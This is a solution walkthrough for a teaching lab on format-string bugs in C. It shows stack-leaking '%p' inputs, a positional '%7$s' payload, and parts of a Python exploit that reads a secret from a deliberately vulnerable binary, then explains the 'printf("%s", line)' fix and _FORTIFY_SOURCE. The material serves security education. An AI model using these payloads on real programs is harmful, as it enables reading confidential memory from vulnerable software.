# Solution — Lab 04.2 Format-string information leak

> **Spoiler warning.** Try the [LAB.md](LAB.md) steps first — especially leaking the stack with `%p %p ...` and spotting where your own `AAAA` lands.
>
> **Time to follow along:** 25–40 minutes.
> **Where to run it:** everything runs from `modules/04-memory-corruption/labs/format-string/`. Needs `gcc`. Binaries build to `/tmp/`.
>
> **On macOS:** this is an x86-64 lab (fixed `-no-pie` addresses, the SysV varargs register/stack layout). Run it in the x86-64 Linux lab container: from the repo root run `make lab-shell`, then `cd /book/modules/04-memory-corruption/labs/format-string`. See `00-setup/macos.md`.

---

## 1. The bug in one paragraph

`vulnerable/fmt.c` does `printf(line)` where `line` is attacker input. `printf` treats its first argument as a **format string**, so any conversion specifiers in the user's input are interpreted. `printf` pulls one argument per specifier from where the calling convention says arguments live — on x86-64 that's the registers `rsi, rdx, rcx, r8, r9`, then successive 8-byte slots up the **stack**, which is exactly where the input buffer sits. That gives a *read primitive*: `%p` walks the slots, and `%N$s` dereferences the Nth slot as a `char*`. By placing the secret's address (which the program conveniently prints) into our own buffer and pointing a positional `%N$s` at it, we read the secret out of memory — **no crash, no overflow**.

---

## 2. Background you need

Read the **Module 04 README** on format strings and the specifier table in LAB.md:

| Specifier | Effect | Primitive |
|---|---|---|
| `%p`, `%x` | print the next slot | read + locate yourself |
| `%s` | treat the next slot as `char*`, print the string there | arbitrary read (if you control the slot) |
| `%7$p` | print the 7th slot (positional) | read a chosen slot |
| `%n` | write "bytes printed so far" to the `int*` in the next slot | arbitrary write |

Two facts drive the exploit:

- The first few specifiers consume **register** args (`rsi…r9`), then subsequent ones walk the **stack**, where your input lives. You find "your" slot by sending a known marker and a positional read until the marker echoes back.
- `printf` stops at the first **NUL** in the format string. An address like `0x404060` contains NUL bytes, so you can't lead with it — put the `%N$s` specifier first (padded to 8-byte alignment) and the raw address as the trailing qword.

---

## 3. Step-by-step walkthrough

All commands run from the lab directory:

```bash
cd modules/04-memory-corruption/labs/format-string
```

### Step 1 — Build and leak the stack

```bash
gcc -O0 -g -no-pie -fno-stack-protector -o /tmp/fmt vulnerable/fmt.c
echo 'AAAA %p %p %p %p %p %p %p %p' | /tmp/fmt
```

(The compiler even warns you: `format not a string literal ... [-Wformat-security]`.)

Real output:

```
secret is stored at 0x404060
enter text: you said: AAAA 0x7ffdadd42d20 (nil) (nil) 0xa (nil) 0x2070252041414141 0x7025207025207025 0x2520702520702520
```

**What it means.** Each `%p` printed one argument slot. Look at the 6th value: `0x2070252041414141`. The low bytes `41414141` are our `AAAA`, and `20252070` is `" %p "` — that's our own input buffer showing up. So **our buffer begins at argument index 6**. (The `(nil)` and `0xa` before it are leftover register/stack contents.)

```
 printf("AAAA %p %p ...")
   arg1 (rsi)  arg2 (rdx) ... ──▶ register/stack junk (0x7ffd…, (nil), 0xa, (nil))
   arg6 ─────────────────────▶ 0x2070252041414141  ← "AAAA %p" = our buffer starts here
```

### Step 2 — Confirm the index with a positional read

```bash
printf 'AAAA%%6$p\n' | /tmp/fmt     # or: echo 'AAAA %6$p'
```

`%6$p` prints slot 6 directly, which should show the bytes of your input — confirming index 6.

### Step 3 — Leak the secret

```bash
python3 exploit/exploit.py /tmp/fmt
```

Real output:

```
[*] secret @ 0x404060
[*] our qword is at argument index 6
[*] program said: enter text: you said: S3CR3T-canary-2f9a....`@@
[*] address slot = 7
EXPLOIT SUCCEEDED: leaked the secret via format string
```

**What happened.** The exploit put `%7$s` (padded) at the start of the input and the address `0x404060` as the trailing 8-byte slot (which lands at index 7). `printf` reached the `%7$s`, took slot 7 (= our planted address), dereferenced it as a `char*`, and printed the secret `S3CR3T-canary-2f9a`. The `....` is the alignment padding and the `` `@@ `` is the leftover address bytes echoed.

```
 input buffer:  [ "%7$s" + "." padding (8-aligned) ][ 0x0000000000404060 ]
                  slot 6 ───────────────────────────  slot 7 ─┘
 printf sees %7$s → reads slot 7 (0x404060) as char* → prints "S3CR3T-canary-2f9a"
```

No memory was corrupted; this is a pure read.

---

## 4. The exploit, explained line by line

`exploit/exploit.py` first reads the secret's address from the banner:

```python
m = re.search(rb"secret is stored at (0x[0-9a-fA-F]+)", base)
addr = int(m.group(1), 16)
```

Then it **finds the slot index** of its own buffer by sending a marker qword and a positional `%i$p`, scanning for the marker in the output:

```python
marker = 0x4141414142424242
for idx in range(1, 40):
    probe = struct.pack("<Q", marker) + f"|%{idx}$p".encode()
    out = run(binary, probe)
    if f"{marker:#x}".encode() in out or b"0x4141414142424242" in out:
        break        # idx = the slot holding a qword at buffer offset 0
```

Then it builds the leak. The crucial trick is **specifier first, address last**, because of the NUL-byte problem:

```python
for k in range(0, 8):
    spec = f"%{idx + k}$s".encode()          # read the (idx+k)-th slot as char*
    pad = (-len(spec)) % 8                    # pad so the address is 8-byte aligned
    prefix = spec + b"." * pad
    payload = prefix + struct.pack("<Q", addr)   # address lands at slot idx+k
    out = run(binary, payload)
    if SECRET_SIG in out:                     # "S3CR3T" leaked → done
        ...
```

Why the loop over `k`: the exact slot the trailing address occupies depends on how long the padded prefix is, so it tries `idx, idx+1, …` until the `%N$s` index matches the slot where the address actually landed. Here it converged at slot 7.

The LAB.md stretch goal extends this to the **`%n` write primitive** (overwrite a global / a GOT entry). `_FORTIFY_SOURCE` refuses `%n` in a writable-memory format string, which is why the patched build adds it as a second layer.

---

## 5. The fix, explained

Vulnerable vs patched — one line:

```c
/* vulnerable/fmt.c */            /* patched/fmt.c */
printf(line);                     printf("%s", line);   // constant format, data as argument
```

The format string is now a **literal the programmer controls**, so no byte of user input is ever interpreted as a conversion. User data flows only through `%s`, which prints it verbatim. The patched build also defines `-D_FORTIFY_SOURCE=2`, which makes glibc abort on a `%n` in a writable-memory format string — a second layer if a format-string bug reappears elsewhere.

You can confirm the patched program treats input literally:

```bash
gcc -O2 -g -no-pie -D_FORTIFY_SOURCE=2 -o /tmp/fmtp patched/fmt.c
echo '%6$s.AAAA' | /tmp/fmtp
```

Real output:

```
secret is stored at 0x404060
enter text: you said: %6$s.AAAA
```

The `%6$s` is printed as text, not interpreted — exactly what we want.

**What the patch does NOT cover.** Format strings that are *partly* attacker-controlled but still passed as the format (`printf(prefix_plus_user)`), or logging frameworks that treat the message as a format. The rule is absolute: **never pass untrusted data as the format argument**, in any language/function — `printf`, `syslog`, `err`, `NSLog`, Python's old `%`/`str.format` on untrusted templates, etc.

---

## 6. Verify

```bash
bash test.sh
```

Real output:

```
== vulnerable ==
[*] secret @ 0x404060
[*] our qword is at argument index 6
[*] program said: enter text: you said: S3CR3T-canary-2f9a....`@@
[*] address slot = 7
EXPLOIT SUCCEEDED: leaked the secret via format string
== patched ==
  [*] secret @ 0x404060
  could not locate buffer slot
  EXPLOIT FAILED
  ok: patched treats input literally
PASS
```

Exit code 0. The patched run can't even locate its buffer slot, because no specifier is interpreted; and the extra check confirms `%6$s` is echoed literally.

---

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| Your `AAAA` never appears in the `%p` leak | It's there as hex — look for `41414141` inside a qword | Scan every slot; it may be split across a qword boundary |
| `%s` crashes the program | You pointed `%s` at a slot holding a non-pointer | Use `%p` first to find a slot you control, then put a valid address there |
| Secret not leaked, no crash | Address placed first → NUL truncated the format | Put `%N$s` first (padded to 8), address as the trailing qword |
| Wrong slot index | Register args shifted your count | Discover the index at runtime (as the exploit does), don't hardcode |
| Patched build still leaks | You compiled the vulnerable source | Confirm the source is `printf("%s", line)` |
| `-Wformat-security` error stops the build | That's the compiler catching the bug | It's a *warning* on the vulnerable build; the patched build is clean |

---

## 8. Check your understanding

<details><summary>1. Where does `printf` get the values it prints for `%p`, and why does that leak the stack?</summary>

From the calling convention's argument slots: on x86-64, first the registers `rsi, rdx, rcx, r8, r9` (the format is in `rdi`), then successive 8-byte slots up the stack. The function was called with only one real argument (the format), so every extra `%p` reads whatever happens to be in those registers/stack slots — including the user's own input buffer, which lives on the stack.
</details>

<details><summary>2. Why can't you just put the secret's address at the front of your input?</summary>

`printf` stops reading the format string at the first NUL byte. A real address like `0x404060` contains NUL bytes (the high-order zeros), so leading with it would end the format before any `%s` runs. The fix is to put the `%N$s` specifier first (padded to 8-byte alignment) and append the address as the trailing qword, so its NULs come after all conversions.
</details>

<details><summary>3. What's the difference between the read primitive (`%s`) and the write primitive (`%n`)?</summary>

`%s` *reads*: it treats a slot as a `char*` and prints the string there — used here to leak the secret. `%n` *writes*: it stores the number of characters printed so far to the `int*` in a slot. With width specifiers to control the count and a controlled pointer, `%n` becomes an arbitrary memory write (e.g. overwriting a GOT entry). This lab focuses on the deterministic read primitive.
</details>

<details><summary>4. Why is `printf("%s", line)` safe when `printf(line)` is not?</summary>

In the safe version the format string is a fixed literal the programmer wrote, so the number and type of conversions is fixed and user data can never be interpreted as specifiers — it only flows through `%s` and is printed verbatim. In the unsafe version the user *is* the format string, so they control the conversions.
</details>

<details><summary>5. `_FORTIFY_SOURCE=2` is on in the patched build. What specifically does it add, and why is it a second layer rather than the fix?</summary>

It makes glibc refuse `%n` when the format string lives in writable memory, blocking the write primitive at runtime. It's a *second* layer because the real fix is the constant format string — FORTIFY wouldn't stop the read primitive (`%s`), and it only helps if a format-string bug sneaks back in. Defense in depth, not a substitute for correct code.
</details>
